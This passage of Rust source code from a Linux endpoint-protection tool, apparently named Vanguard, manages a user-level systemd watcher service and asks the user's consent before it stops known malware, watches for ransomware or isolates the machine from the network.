    for l in texte.lines() {
        println!("    {GRIS}{}{RESET}", crate::ui::affichable(l));
    }
    crate::protection::temps_reel::dire_si_coupee(crate::protection::temps_reel::Ou::Surveillance);
    println!();
    println!("{}", aussi_les_fichiers());
    if !demander(tr!(
        "\n  Allumer le veilleur ? [o/N] : ",
        "\n  Turn the watcher on? [y/N]: "
    ))
    .oui()
    {
        trp!("  Rien n'est posé.", "  Nothing is set up.");
        return true;
    }
    // La copie locale (Vanguard lancé depuis la clé) se fait maintenant, après l'accord ; un autre chemin que celui
    // montré, et rien n'est posé.
    let reel = crate::reseau::surveillance::executable();
    if reel.as_deref() != Some(exe.as_str()) {
        trp!(
            "  ✖ La copie locale de Vanguard n'a pas pu se faire ({}) : rien n'est posé.",
            "  ✖ The local copy of Vanguard could not be made ({}): nothing is set up.",
            crate::ui::affichable(&exe)
        );
        return false;
    }
    // Revu juste avant d'écrire : une unité étrangère posée pendant la question n'est pas écrasée non plus.
    if let Err(raison) = place_libre(std::fs::read(&chemin)) {
        trp!("  ✖ {}", "  ✖ {}", raison);
        return false;
    }
    // Déjà en marche (un veilleur d'avant une mise à jour) : « enable --now » ne le relance pas, et l'ancien
    // programme resterait en mémoire.
    let deja_active = crate::machine::linux::natif::unite_activee(UNITE, true) == Some(true);
    let crees = chemin
        .parent()
        .map_or(0, |d| niveaux_absents(d, &crate::socle::maison()));
    let ecrit =
        chemin.parent().is_some_and(|d| std::fs::create_dir_all(d).is_ok()) && std::fs::write(&chemin, &texte).is_ok();
    if ecrit && crees > 0 {
        let note = crate::socle::dossier_local().join(DOSSIER_UNITES_CREE);
        marquer(&note);
        let _ = std::fs::write(&note, crees.to_string());
    }
    let reussi = ecrit
        && super::dbus::actions::utilisateur(super::dbus::actions::Geste::Recharger, "")
        // Un veilleur arrêté par StartLimitBurst (cinq échecs dans l'heure) ne repartirait pas : la personne vient de
        // le demander, l'échec d'avant est oublié. Sans effet sur une unité saine ; son refus n'arrête pas le reste.
        && {
            let _ = super::dbus::actions::utilisateur(super::dbus::actions::Geste::RemettreEchecs, UNITE);
            true
        }
        && super::dbus::actions::utilisateur(super::dbus::actions::Geste::Activer { maintenant: true }, UNITE)
        && (!deja_active || super::dbus::actions::utilisateur(super::dbus::actions::Geste::RedemarrerSiActive, UNITE));
    crate::changements::noter(
        &[vec![
            format!("{} → {}", tr!("écrire", "write"), chemin.display()),
            "systemctl --user daemon-reload".to_string(),
            format!("systemctl --user reset-failed {UNITE}"),
            format!("systemctl --user enable --now {UNITE}"),
        ]],
        &[reussi],
    );
    if !reussi {
        trp!(
            "  ✖ Le veilleur n'a pas pu être allumé (journalctl --user -u {UNITE} dit pourquoi).",
            "  ✖ The watcher could not be turned on (journalctl --user -u {UNITE} tells why)."
        );
        return false;
    }
    marquer(&fichier_voulu());
    voulues::noter(Defense::Veilleur, true);
    crate::programmes_poses::noter(
        crate::programmes_poses::Tache::Veilleur,
        std::path::Path::new(&exe),
        &std::fs::read(&chemin),
    );
    std::thread::sleep(Duration::from_secs(3));
    if lire_etat().is_some_and(|e| vivant_d_apres(&e, maintenant()) && e.raison_arret.is_none()) {
        trp!(
            "  {VERT}✔{RESET} Veilleur allumé : ses alertes vont au tableau de bord (vanguard tableau-de-bord), le grave en notification.",
            "  {VERT}✔{RESET} Watcher on: its alerts go to the dashboard (vanguard dashboard), what is serious as a notification."
        );
    } else {
        trp!(
            "  ⚠ Veilleur posé, pas encore vu en marche : « vanguard veilleur » le redit dans un instant ; journalctl --user -u {UNITE} dit pourquoi.",
            "  ⚠ Watcher set up, not seen running yet: “vanguard watcher” tells again in a moment; journalctl --user -u {UNITE} tells why."
        );
    }
    // Après l'allumage, deux accords à part : l'arrêt du malware connu, puis la surveillance des dossiers personnels
    // contre les rançongiciels (point ouvert 6).
    proposer_arret();
    proposer_rancon();
    true
}

/// Peut-on écrire notre unité, d'après ce qui est à sa place (`std::fs::read`) ? Seulement si rien n'y est, ou si
/// c'est déjà la nôtre : une unité du même nom posée par quelqu'un d'autre n'est jamais écrasée, puisque « off » ne
/// pourrait pas la rendre. `Err` : pourquoi rien n'est posé.
fn place_libre(existant: std::io::Result<Vec<u8>>) -> Result<(), String> {
    match existant {
        Ok(octets) if notre_unite(&String::from_utf8_lossy(&octets)) => Ok(()),
        Ok(_) => Err(trf!(
            "Une unité {UNITE} existe déjà et Vanguard ne l'a pas posée : rien n'est posé, elle reste telle quelle.",
            "A {UNITE} unit already exists and Vanguard did not set it up: nothing is set up, it stays as it is."
        )),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(e) => Err(trf!(
            "L'unité {UNITE} déjà en place ne se lit pas ({e}) : rien n'est posé.",
            "The {UNITE} unit already in place cannot be read ({e}): nothing is set up."
        )),
    }
}

fn couper() {
    let chemin = fichier_unite();
    let texte = std::fs::read_to_string(&chemin).ok();
    let activee = crate::machine::linux::natif::unite_activee(UNITE, true) == Some(true);
    if texte.is_none() && !activee && !voulu() {
        trp!(
            "  {VERT}✔{RESET} Le veilleur est déjà coupé : rien à retirer.",
            "  {VERT}✔{RESET} The watcher is already off: nothing to remove."
        );
        // Noté coupé par la personne : un état douteux (ou une marque effacée hors de Vanguard) ne se dit plus.
        oublier_le_choix(&Retire::Fait, &crate::socle::dossier_local());
        return;
    }
    let a_nous = texte.as_deref().is_some_and(notre_unite);
    trp!(
        "  Le veilleur sera arrêté (systemctl --user disable --now {UNITE}).",
        "  The watcher will be stopped (systemctl --user disable --now {UNITE})."
    );
    match (&texte, a_nous) {
        (Some(_), true) => trp!(
            "  Son unité sera retirée : {}",
            "  Its unit will be removed: {}",
            crate::ui::chemin_affichable(&chemin)
        ),
        (Some(_), false) => trp!(
            "  Une unité de ce nom existe, mais Vanguard ne l'a pas posée : elle sera arrêtée et restera en place ({}).",
            "  A unit of that name exists, but Vanguard did not set it up: it will be stopped and stay in place ({}).",
            crate::ui::chemin_affichable(&chemin)
        ),
        (None, _) => {}
    }
    if !demander(tr!(
        "\n  Couper le veilleur ? [o/N] : ",
        "\n  Turn the watcher off? [y/N]: "
    ))
    .oui()
    {
        trp!("  Rien n'est changé.", "  Nothing is changed.");
        return;
    }
    match retirer_sans_question(&chemin, true) {
        Retire::Fait => trp!("  {VERT}✔{RESET} Veilleur coupé.", "  {VERT}✔{RESET} Watcher off."),
        Retire::Echoue(raison) => trp!(
            "  ✖ Le veilleur n'a pas pu être coupé entièrement ({}) : systemctl --user status {UNITE} dit où il en est.",
            "  ✖ The watcher could not be turned off completely ({}): systemctl --user status {UNITE} tells where it stands.",
            raison
        ),
        Retire::NonVerifie(raison) => trp!(
            "  ⚠ Veilleur coupé, sans que ce soit vérifié ({}) : systemctl --user status {UNITE} dit où il en est.",
            "  ⚠ Watcher off, without this being checked ({}): systemctl --user status {UNITE} tells where it stands.",
            raison
        ),
    }
}

/// Ce qu'a donné un retrait du veilleur, constaté après coup.
#[derive(Debug, PartialEq, Eq)]
pub(crate) enum Retire {
    Fait,
    /// Quelque chose reste (l'unité, l'activation, le service en marche), ou l'unité n'est plus celle de Vanguard.
    Echoue(String),
    /// Rien ne montre qu'il reste, mais systemd n'a pas confirmé l'arrêt.
    NonVerifie(String),
}

/// Arrête le veilleur puis retire son unité `chemin`, sans rien demander : montré et accepté avant, par « vanguard
/// veilleur off » ou par la désinstallation, qui partagent ainsi le même retrait. Une unité du même nom que Vanguard
/// n'a pas posée n'est jamais effacée ; elle est seulement arrêtée si `arreter_l_etrangere` (« off » l'a annoncé),
/// sinon rien n'y est fait. Le retrait est constaté ensuite (unité relue, plus activée, service plus en marche),
/// jamais supposé. La note du choix et l'état partent avec, sans quoi le bilan dirait le veilleur disparu sans avoir
/// été coupé, sauf si quelque chose reste (voir `oublier_le_choix`).
pub(crate) fn retirer_sans_question(chemin: &std::path::Path, arreter_l_etrangere: bool) -> Retire {
    // Relue juste avant : une unité étrangère posée depuis ce qui a été montré n'est pas effacée.
    let presente = std::fs::symlink_metadata(chemin).is_ok();
    let a_nous = std::fs::read(chemin).is_ok_and(|o| notre_unite(&String::from_utf8_lossy(&o)));
    if presente && !a_nous && !arreter_l_etrangere {
        return Retire::Echoue(trf!(
            "{} n'est plus l'unité de Vanguard : gardée telle quelle, rien n'est arrêté",
            "{} is no longer Vanguard's unit: kept as it is, nothing is stopped",
            crate::ui::chemin_affichable(chemin)
        ));
    }
    // Lu avant l'arrêt : le service le réécrit tant qu'il tourne, et il dit quel processus vérifier ensuite.
    let avant = lire_etat();
    // Couper le veilleur ne doit pas laisser un programme gelé : on dégèle ce qu'il avait gelé (« Reprendre »).
    if let Some(e) = &avant
        && !e.pids_geles.is_empty()
    {
        reponse::reprendre(&e.pids_geles);
    }
    let arrete = super::dbus::actions::utilisateur(super::dbus::actions::Geste::Desactiver { maintenant: true }, UNITE);
    let mut commandes = vec![format!("systemctl --user disable --now {UNITE}")];
    if a_nous {
        commandes.push(format!("{} {}", tr!("retirer", "remove"), chemin.display()));
        let _ = std::fs::remove_file(chemin);
        if let Some(d) = chemin.parent() {
            let note = crate::socle::dossier_local().join(DOSSIER_UNITES_CREE);
            for retire in retirer_dossier_cree(d, &note, &crate::socle::maison()) {
                commandes.push(format!("{} {}", tr!("retirer", "remove"), retire.display()));
            }
        }
    }
    commandes.push("systemctl --user daemon-reload".to_string());
    let _ = super::dbus::actions::utilisateur(super::dbus::actions::Geste::Recharger, "");
    let encore_la = a_nous && std::fs::symlink_metadata(chemin).is_ok();
    let activee = crate::machine::linux::natif::unite_activee(UNITE, true);
    let tourne = avant.as_ref().filter(|e| en_marche(e)).map(|e| e.pid);
    let issue = if encore_la {
        Retire::Echoue(trf!(
            "unité encore là : {}",
            "unit still there: {}",
            crate::ui::chemin_affichable(chemin)
        ))
    } else if let Some(pid) = tourne {
        Retire::Echoue(trf!(
            "toujours en marche (processus {pid}) : systemctl --user stop {UNITE}",
            "still running (process {pid}): systemctl --user stop {UNITE}"
        ))
    } else if activee == Some(true) {
        Retire::Echoue(trf!(
            "toujours activée : systemctl --user disable {UNITE}",
            "still enabled: systemctl --user disable {UNITE}"
        ))
    } else if !arrete && presente {
        // Une unité absente rend disable en échec sans que rien ne tourne ; présente, l'échec veut dire que systemd
        // n'a pas répondu : rien ne la montre en marche, mais l'arrêt n'est pas confirmé.
        Retire::NonVerifie(
            tr!(
                "systemctl --user n'a pas confirmé l'arrêt ; aucun veilleur n'est vu en marche",
                "systemctl --user did not confirm the stop; no watcher is seen running"
            )
            .to_string(),
        )
    } else {
        Retire::Fait
    };
    oublier_le_choix(&issue, &crate::socle::dossier_local());
    crate::changements::noter(&[commandes], &[issue == Retire::Fait]);
    issue
}

/// Au plus trois niveaux créés par « on » : ~/.config/systemd/user, ~/.config/systemd, ~/.config.
const NIVEAUX_CREES_MAX: usize = 3;

/// Combien de dossiers `create_dir_all(dossier)` va créer : `dossier` et ses parents absents, jamais `racine` (le
/// dossier personnel) ni au-dessus, au plus `NIVEAUX_CREES_MAX`.
fn niveaux_absents(dossier: &std::path::Path, racine: &std::path::Path) -> usize {
    dossier
        .ancestors()
        .take_while(|d| *d != racine && d.starts_with(racine) && std::fs::symlink_metadata(d).is_err())
        .take(NIVEAUX_CREES_MAX)
        .count()
}

/// Retire le dossier des unités `dossier` et les parents que « on » a créés avec lui (le nombre noté dans `note`),
/// chacun seulement s'il est vide ; rend ceux qui sont retirés. `remove_dir` ne retire qu'un dossier vide et jamais
/// à travers un lien : rien d'autre ne part. On remonte au plus `NIVEAUX_CREES_MAX`, jamais jusqu'à `racine` (le
/// dossier personnel), et on s'arrête au premier qui reste. La note part quand `dossier` n'existe plus ; gardée tant
/// qu'il reste quelque chose dedans (une autre unité). Une note vide ou illisible vaut un niveau.
fn retirer_dossier_cree(dossier: &std::path::Path, note: &std::path::Path, racine: &std::path::Path) -> Vec<PathBuf> {
    let Ok(texte) = std::fs::read_to_string(note) else {
        return Vec::new();
    };
    let niveaux = texte.trim().parse::<usize>().unwrap_or(1).clamp(1, NIVEAUX_CREES_MAX);
    let mut retires = Vec::new();
    for d in dossier.ancestors().take(niveaux) {
        if d == racine || !d.starts_with(racine) || std::fs::remove_dir(d).is_err() {
            break;
        }
        retires.push(d.to_path_buf());
    }
    if std::fs::symlink_metadata(dossier).is_err() {
        let _ = std::fs::remove_file(note);
    }
    retires
}

/// Efface la note du choix et l'état du dossier `dossier`, seulement si rien ne reste. Un veilleur encore en marche
/// ou activé, privé de sa note, serait dit « coupé, comme par défaut » au bilan : le retrait raté compterait comme
/// fait. Gardés, le bilan dit l'écart (unité retirée mais voulue, service vivant). Le choix compte aussi pour la
/// désinstallation, qui peut garder le dossier de données.
///
/// L'arrêt est noté dans l'état scellé des défenses voulues (`voulues`), avec le geste au journal : seul lui fait dire
/// au bilan que le veilleur est coupé normalement. L'état du service part avec son sceau (effacé à la main, il se
/// dirait falsifié).
fn oublier_le_choix(issue: &Retire, dossier: &std::path::Path) {
    if !matches!(issue, Retire::Echoue(_)) {
        // L'arrêt d'abord, puis les marques : interrompu entre les deux, il reste une marque de trop (le veilleur se
        // dit voulu et absent), jamais des marques effacées sans arrêt noté. Une défense jamais notée n'a pas d'arrêt
        // à noter (la veille anti-rançongiciel jamais voulue).
        for d in [
            Defense::Veilleur,
            Defense::ArretVeilleur,
            Defense::Rancongiciel,
            Defense::IsolementRancon,
        ]
        .into_iter()
        .filter(|d| voulues::souvenir_dans(dossier, *d) != voulues::Souvenir::Jamais)
        {
            if let Err(e) = voulues::noter_dans(dossier, d, false, true) {
                crate::modele::Echec::echoue("veilleur/oublier", e.to_string()).journaliser();
            }
        }
        let _ = std::fs::remove_file(dossier.join(VOULU));
        let _ = crate::sceau::effacer_dans(dossier, ETAT);
        let _ = std::fs::remove_file(dossier.join(RANCON_VOULU));
        crate::programmes_poses::oublier_dans(dossier, crate::programmes_poses::Tache::Veilleur);
    }
}

// ───────────────────────────── Commande, menu, bilan ─────────────────────────────

/// `vanguard veilleur [on|off]`, `vanguard veilleur rancongiciel [on|off]`, et le service lui-même (`--servir`).
pub(crate) fn commande(etat: Option<&str>, sous_etat: Option<&str>, servir: bool) {
    if servir {
        std::process::exit(self::servir());
    }
    if matches!(etat, Some("rancongiciel" | "ransomware")) {
        return commande_rancon(sous_etat);
    }
    if etat == Some("connus") {
        return commande_arret(sous_etat);
    }
    if etat == Some("isolement") {
        return commande_isolement(sous_etat);
    }
    titre(tr!(
        "Veilleur : lancements, connexions et fichiers",
        "Watcher: launches, connections and files"
    ));
    match etat {
        // R4-VEILLEUR-1 : un refus de pose ou un allumage manqué rend 1, comme la surveillance et l'entretien ; un
        // « n » de la personne, 0.
        Some("on") => {
            if !allumer() {
                crate::machine::quitter(1);
            }
        }
        Some("off") => couper(),
        _ => {
            let c = constat();
            let signe = match c.probleme {
                None => format!("{VERT}✔{RESET} "),
                Some(n) => format!("{}⚠{RESET} ", couleur(n)),
            };
            afficher_aligne(&format!("  {signe}"), &c.message, 4, "");
            // La proposition inverse, seulement à quelqu'un qui peut répondre.
            if std::io::stdin().is_terminal() {
                println!();
                if crate::machine::linux::natif::unite_activee(UNITE, true) == Some(true) {
                    // Allumé avant que le veilleur n'arrête quoi que ce soit : son accord ne vaut pas pour l'arrêt,
                    // qui se demande à part, une seule fois ; après un « non », la question suivante n'enchaîne pas
                    // sur « couper le veilleur ».
                    match suite_si_actif(&voulues::souvenir(Defense::ArretVeilleur)) {
                        SuiteActif::ProposerArret => {
                            proposer_arret();
                        }
                        SuiteActif::ProposerCoupure => couper(),
                    }
                } else {
                    allumer();
                }
            }
        }
    }
}

// ───────────────────────────── Accord de l'arrêt du malware connu ─────────────────────────────

/// Ce que `vanguard veilleur` propose quand le veilleur tourne.
#[derive(Debug, PartialEq, Eq)]
enum SuiteActif {
    /// L'arrêt du malware connu n'a jamais été demandé (ou l'état ne se croit pas) : le demander, et rien d'autre.
    ProposerArret,
    /// Il a déjà été accepté, refusé ou retiré : proposer de couper le veilleur, comme avant.
    ProposerCoupure,
}

/// Pur : la suite d'après ce qui est noté de l'arrêt du malware connu. Un refus est noté (`Arretee`) : il n'est pas
/// redemandé à chaque appel ; « vanguard veilleur connus on » le permet toujours.
fn suite_si_actif(arret: &voulues::Souvenir) -> SuiteActif {
    match arret {
        voulues::Souvenir::Jamais | voulues::Souvenir::Douteux(_) => SuiteActif::ProposerArret,
        voulues::Souvenir::Voulue(_) | voulues::Souvenir::Arretee(_) => SuiteActif::ProposerCoupure,
    }
}

/// Le texte d'accord de l'arrêt du malware connu au lancement : lu avant la question, dans la langue du bureau. Un
/// accord à part de celui du veilleur, donné quand le veilleur n'arrêtait rien (critique C11 de la conception).
fn texte_accord_arret() -> &'static str {
    tr!(
        "Le veilleur peut arrêter tout seul un programme de votre compte au moment où il se lance, s'il est certain : son empreinte est celle d'un logiciel malveillant connu (MalwareBazaar, les 48 dernières heures), ou il porte la marque d'essai EICAR (pour vérifier que l'arrêt marche). Il tente de le geler avec sa lignée et les autres copies repérées, relève la preuve, puis l'arrête et met son fichier en quarantaine (« Ce que Vanguard a changé » l'annule). Seulement avec la protection active (Programmes en automatique), et seulement un fichier de votre compte posé dans vos dossiers (dossier personnel, dossiers temporaires). Jamais un programme du système, un programme installé (/opt, Flatpak, Steam, AppImage), un processus critique, Vanguard, ni un accès à distance pendant une session : une alerte seulement. Un programme d'un autre compte, setuid, ou qui se rend illisible n'est pas lu du tout : le bilan et « Bloquer » le voient. Un enfant qui a lancé un autre programme et quitté sa lignée lui échappe. Un programme malveillant de votre compte peut éteindre le veilleur : ce n'est pas un rempart, vos mises à jour et votre sauvegarde restent la vraie protection.",
        "The watcher can stop a program of your account by itself as it starts, if it is certain: its fingerprint is that of known malware (MalwareBazaar, the last 48 hours), or it carries the EICAR test mark (to check that stopping works). It tries to freeze it along with its descendants and other identified copies, records the evidence, then stops it and quarantines its file (“What Vanguard changed” undoes it). Only with active protection (Programs on automatic), and only a file of your account placed in your folders (home folder, temporary folders). Never a system program, an installed program (/opt, Flatpak, Steam, AppImage), a critical process, Vanguard, or remote access during a session: an alert only. A program of another account, setuid, or that makes itself unreadable is not read at all: the scan and “Block” see it. A child that started another program and left its lineage escapes it. A malicious program in your account can switch the watcher off: it is not a wall, your updates and your backup remain the real protection."
    )
}

/// Propose l'arrêt du malware connu, à quelqu'un qui peut répondre seulement. Un non garde le veilleur tel quel (il
/// observe). `true` : la question a été posée.
fn proposer_arret() -> bool {
    if arret_voulu() || !std::io::stdin().is_terminal() {
        return false;
    }
    println!();
    afficher_aligne("  ", texte_accord_arret(), 2, "");
    if demander(tr!(
        "\n  Arrêter tout seul le malware connu de votre compte à son lancement ? [o/N] : ",
        "\n  Stop known malware of your account by itself as it starts? [y/N]: "
    ))
    .oui()
    {
        activer_arret();
    } else {
        // Le refus est noté (sans geste au journal : rien n'a changé sur l'ordinateur), pour ne pas être redemandé.
        if let Err(e) = voulues::noter_dans(&crate::socle::dossier_local(), Defense::ArretVeilleur, false, false) {
            crate::modele::Echec::echoue("voulues/noter", e.to_string()).journaliser();
        }
        trp!(
            "  Le veilleur observe et alerte, sans rien arrêter ; « vanguard veilleur connus on » le permettra.",
            "  The watcher watches and alerts, stopping nothing; “vanguard watcher known on” will allow it."
        );
    }
    true
}

/// Note l'accord, et dit si la protection active le laisse agir dès maintenant. Le service relit l'accord à chaque
/// programme certain : rien à relancer.
fn activer_arret() {
    voulues::noter(Defense::ArretVeilleur, true);
    trp!(
        "  {VERT}✔{RESET} Arrêt du malware connu accepté : un programme certain de votre compte sera gelé, arrêté et mis en quarantaine à son lancement.",
        "  {VERT}✔{RESET} Known malware stop accepted: a certain program of your account will be frozen, stopped and quarantined as it starts."
    );
    if !crate::protection::blocage::arret_automatique_programmes_permis() {
        trp!(
            "  ⚠ La protection active n'arrête rien toute seule pour l'instant (Programmes pas en automatique, en pause, ou Vanguard en administrateur) : « vanguard blocage auto » la règle ; d'ici là, une alerte seulement.",
            "  ⚠ Active protection stops nothing by itself for now (Programs not on automatic, paused, or Vanguard as administrator): “vanguard blocking auto” sets it; until then, an alert only."
        );
    }
}

/// `vanguard veilleur connus [on|off]`.
fn commande_arret(sous_etat: Option<&str>) {
    titre(tr!(
        "Veilleur : malware connu au lancement",
        "Watcher: known malware at launch"
    ));
    match sous_etat {
        Some("on") => {
            if !voulu() && crate::machine::linux::natif::unite_activee(UNITE, true) != Some(true) {
                trp!(
                    "  Allumez d'abord le veilleur : « vanguard veilleur on » (il propose l'arrêt du malware connu).",
                    "  Turn the watcher on first: “vanguard watcher on” (it offers the known malware stop)."
                );
                return;
            }
            if arret_voulu() {
                trp!(
                    "  {VERT}✔{RESET} L'arrêt du malware connu est déjà accepté.",
                    "  {VERT}✔{RESET} The known malware stop is already accepted."
                );
                return;
            }
            afficher_aligne("  ", texte_accord_arret(), 2, "");
            if demander(tr!("\n  Accepter ? [o/N] : ", "\n  Accept? [y/N]: ")).oui() {
                activer_arret();
            } else {
                trp!("  Rien n'est changé.", "  Nothing is changed.");
            }
        }
        Some("off") => {
            // Jamais accepté : rien à noter (un état douteux, lui, se note coupé).
            if voulues::souvenir(Defense::ArretVeilleur) != voulues::Souvenir::Jamais {
                voulues::noter(Defense::ArretVeilleur, false);
            }
            trp!(
                "  {VERT}✔{RESET} Le veilleur n'arrête plus rien tout seul : il observe et alerte.",
                "  {VERT}✔{RESET} The watcher no longer stops anything by itself: it watches and alerts."
            );
        }
        _ => {
            let arretes = lire_etat().map_or(0, |e| e.connus_arretes);
            let message = if arret_voulu() {
                trf!(
                    "Arrêt du malware connu : accepté ({}). {arretes} programme(s) arrêté(s) depuis le démarrage du veilleur. « vanguard veilleur connus off » le retire.",
                    "Known malware stop: accepted ({}). {arretes} program(s) stopped since the watcher started. “vanguard watcher known off” withdraws it.",
                    if crate::protection::blocage::arret_automatique_programmes_permis() {
                        tr!("la protection active le permet", "active protection allows it")
                    } else {
                        tr!(
                            "mais la protection active n'arrête rien toute seule pour l'instant",
                            "but active protection stops nothing by itself for now"
                        )
                    }
                )
            } else {
                tr!(
                    "Arrêt du malware connu : pas accepté ; le veilleur observe et alerte. « vanguard veilleur connus on » le propose.",
                    "Known malware stop: not accepted; the watcher watches and alerts. “vanguard watcher known on” offers it."
                )
                .to_string()
            };
            afficher_aligne("  ", &message, 4, "");
        }
    }
}

// ───────────────────────────── Accord de la veille anti-rançongiciel ─────────────────────────────

/// Le texte d'accord de la surveillance des fichiers (plan §5) : lu avant la question, dans la langue du bureau.
fn texte_accord_rancon() -> &'static str {
    tr!(
        "Le veilleur surveillera aussi vos dossiers personnels en direct. Il lit au plus 12 Kio des fichiers qui viennent d'être réécrits, en mémoire, pour voir s'ils sont chiffrés ; rien ne quitte cet ordinateur. Avec la protection active, il peut geler puis arrêter tout seul un rançongiciel quasi certain. Un programme malveillant de votre compte peut l'éteindre : ce n'est pas un rempart, votre sauvegarde reste la vraie protection.",
        "The watcher will also watch your personal folders live. It reads at most 12 KiB of files that were just rewritten, in memory, to see whether they are encrypted; nothing leaves this computer. With active protection, it can freeze then stop an almost certain ransomware by itself. A malicious program in your account can switch it off: it is not a wall, your backup remains the real protection."
    )
}

/// Après l'allumage du veilleur, propose d'ajouter la surveillance des fichiers (point ouvert 6 : même « on »). À
/// quelqu'un qui peut répondre seulement.
fn proposer_rancon() {
    if rancon_voulu() || !std::io::stdin().is_terminal() {
        return;
    }
    println!();
    afficher_aligne("  ", texte_accord_rancon(), 2, "");
    if !demander(tr!(
        "\n  Surveiller aussi vos dossiers personnels contre les rançongiciels ? [o/N] : ",
        "\n  Also watch your personal folders against ransomware? [y/N]: "
    ))
    .oui()
    {
        trp!(
            "  La surveillance des fichiers reste coupée ; « vanguard veilleur rancongiciel on » l'allumera.",
            "  File watching stays off; “vanguard watcher ransomware on” will turn it on."
        );
        return;
    }
    activer_rancon();
}

/// Note le choix, propose les pièges s'il n'y en a pas, et redémarre le service pour qu'il prenne la surveillance.
fn activer_rancon() {
    marquer(&fichier_rancon_voulu());
    voulues::noter(Defense::Rancongiciel, true);
    let _ = super::dbus::actions::utilisateur(super::dbus::actions::Geste::RedemarrerSiActive, UNITE);
    trp!(
        "  {VERT}✔{RESET} Surveillance des fichiers allumée : une rafale de chiffrement vous alerte en quelques secondes.",
        "  {VERT}✔{RESET} File watching on: an encryption burst alerts you within seconds."
    );
    trp!(
        "  Limite : un programme qui écrit par un lien physique placé hors de ces dossiers échappe à cette veille ; les pièges restent vérifiés chaque heure.",
        "  Limit: a program writing through a hard link placed outside these folders escapes this watch; decoys are still checked hourly."
    );
    if crate::protection::pieges::chemins_poses().is_empty() {
        trp!(
            "  Aucun fichier-piège posé : « vanguard pieges » en pose (accord séparé) ; ils rendent l'arrêt automatique possible.",
            "  No decoy file placed: “vanguard decoys” places some (separate consent); they make the automatic stop possible."
        );
    }
}

// ───────────────────────────── Accord de l'isolement du réseau (défense R5) ─────────────────────────────

/// L'isolement du réseau pendant la réponse à un rançongiciel est-il accepté ? L'état scellé seul (`voulues`).
pub(crate) fn isolement_voulu() -> bool {
    matches!(
        voulues::souvenir(Defense::IsolementRancon),
        voulues::Souvenir::Voulue(_)
    )
}

/// Le texte d'accord de l'isolement du réseau (défense R5) : lu avant la question.
fn texte_accord_isolement() -> &'static str {
    tr!(
        "Quand le veilleur gèle un rançongiciel quasi certain (des fichiers chiffrés en rafale, un fichier-piège touché), il peut aussi isoler l'ordinateur du réseau, entre le gel et l'arrêt : tout est coupé en entrée et en sortie, sauf la boucle locale, DHCP, le DNS en place et la session à distance en cours (jamais coupée ; si elle ne se reconnaît pas avec certitude, rien n'est isolé). Aucun serveur de Vanguard n'est gardé : Vanguard ne se met plus à jour (ni programme ni listes de menaces) pendant cet isolement, jusqu'à la levée. Cela coupe l'envoi de vos fichiers et la propagation vers les autres ordinateurs pendant l'arrêt. Seulement avec la protection active (Programmes en automatique) et la veille anti-rançongiciel. Il faut les droits d'administrateur : la fenêtre de mot de passe du système les demande, et le service du veilleur, durci, ne peut pas encore les demander seul ; l'alerte dit alors que rien n'est isolé et « vanguard blocage isoler » le fait. L'isolement dure jusqu'à « vanguard blocage annuler », même après un redémarrage.",
        "When the watcher freezes an almost certain ransomware (files encrypted in a burst, a decoy file touched), it can also isolate the computer from the network, between the freeze and the stop: everything is cut in and out, except loopback, DHCP, the current DNS and the current remote session (never cut; if it cannot be recognized with certainty, nothing is isolated). No Vanguard server is kept: Vanguard no longer updates itself (neither the program nor the threat lists) during this isolation, until it is lifted. This cuts the sending of your files and the spread to other computers during the stop. Only with active protection (Programs on automatic) and the ransomware watch. It needs administrator rights: the system's password window asks for them, and the watcher's hardened service cannot ask for them by itself yet; the alert then says that nothing is isolated and “vanguard blocking isolate” does it. The isolation lasts until “vanguard blocking undo”, even after a restart."
    )
}

/// `vanguard veilleur isolement [on|off]`.
fn commande_isolement(sous_etat: Option<&str>) {
    titre(tr!(
        "Veilleur : isolement du réseau (rançongiciel)",
        "Watcher: network isolation (ransomware)"
    ));
    match sous_etat {
        Some("on") => {
            if !rancon_voulu() {
                trp!(
                    "  Allumez d'abord la veille anti-rançongiciel : « vanguard veilleur rancongiciel on ».",
                    "  Turn the ransomware watch on first: “vanguard watcher ransomware on”."
                );
                return;
            }
            if isolement_voulu() {
                trp!(
                    "  {VERT}✔{RESET} L'isolement du réseau est déjà accepté.",
                    "  {VERT}✔{RESET} Network isolation is already accepted."
                );
                return;
            }
            afficher_aligne("  ", texte_accord_isolement(), 2, "");
            if demander(tr!("\n  Accepter ? [o/N] : ", "\n  Accept? [y/N]: ")).oui() {
                voulues::noter(Defense::IsolementRancon, true);
                trp!(
                    "  {VERT}✔{RESET} Isolement du réseau accepté pour un rançongiciel quasi certain.",
                    "  {VERT}✔{RESET} Network isolation accepted for an almost certain ransomware."
                );
                if !crate::protection::blocage::arret_automatique_programmes_permis() {
                    trp!(
                        "  ⚠ La protection active n'agit pas seule pour l'instant (Programmes pas en automatique, en pause, ou Vanguard en administrateur) : rien ne sera isolé ; « vanguard blocage auto » la règle.",
                        "  ⚠ Active protection does not act by itself for now (Programs not on automatic, paused, or Vanguard as administrator): nothing will be isolated; “vanguard blocking auto” sets it."
                    );
                }
            } else {
                trp!("  Rien n'est changé.", "  Nothing is changed.");
            }
        }
        Some("off") => {
            if voulues::souvenir(Defense::IsolementRancon) != voulues::Souvenir::Jamais {
                voulues::noter(Defense::IsolementRancon, false);
            }
            trp!(
                "  {VERT}✔{RESET} Le veilleur n'isole plus l'ordinateur tout seul (un isolement en place reste : « vanguard blocage annuler » le lève).",
                "  {VERT}✔{RESET} The watcher no longer isolates the computer by itself (an isolation in place stays: “vanguard blocking undo” lifts it)."
            );
        }
        _ => {
            let message = if isolement_voulu() {
                tr!(
                    "Isolement du réseau pour un rançongiciel quasi certain : accepté. « vanguard veilleur isolement off » le retire.",
                    "Network isolation for an almost certain ransomware: accepted. “vanguard watcher isolation off” withdraws it."
                )
            } else {
                tr!(
                    "Isolement du réseau pour un rançongiciel quasi certain : pas accepté. « vanguard veilleur isolement on » le propose.",
                    "Network isolation for an almost certain ransomware: not accepted. “vanguard watcher isolation on” offers it."
                )
            };
            afficher_aligne("  ", message, 2, "");
        }
    }
}

/// Ce que le veilleur a effectivement démarré, et si une partie reste non vérifiée.
fn etat_des_dossiers(e: &Etat) -> (String, bool) {
    if !e.rancon_actif {
        let raison = e.rancon_sans.as_deref().unwrap_or_else(|| {
            tr!(
                "démarrage de la surveillance non confirmé",
                "file monitoring startup not confirmed"
            )
        });
        return (
            trf!(
                "Veille anti-rançongiciel voulue mais inactive : {raison}.",
                "Ransomware watch wanted but inactive: {raison}."
            ),
            true,
        );
    }
    let mut phrase = trf!(
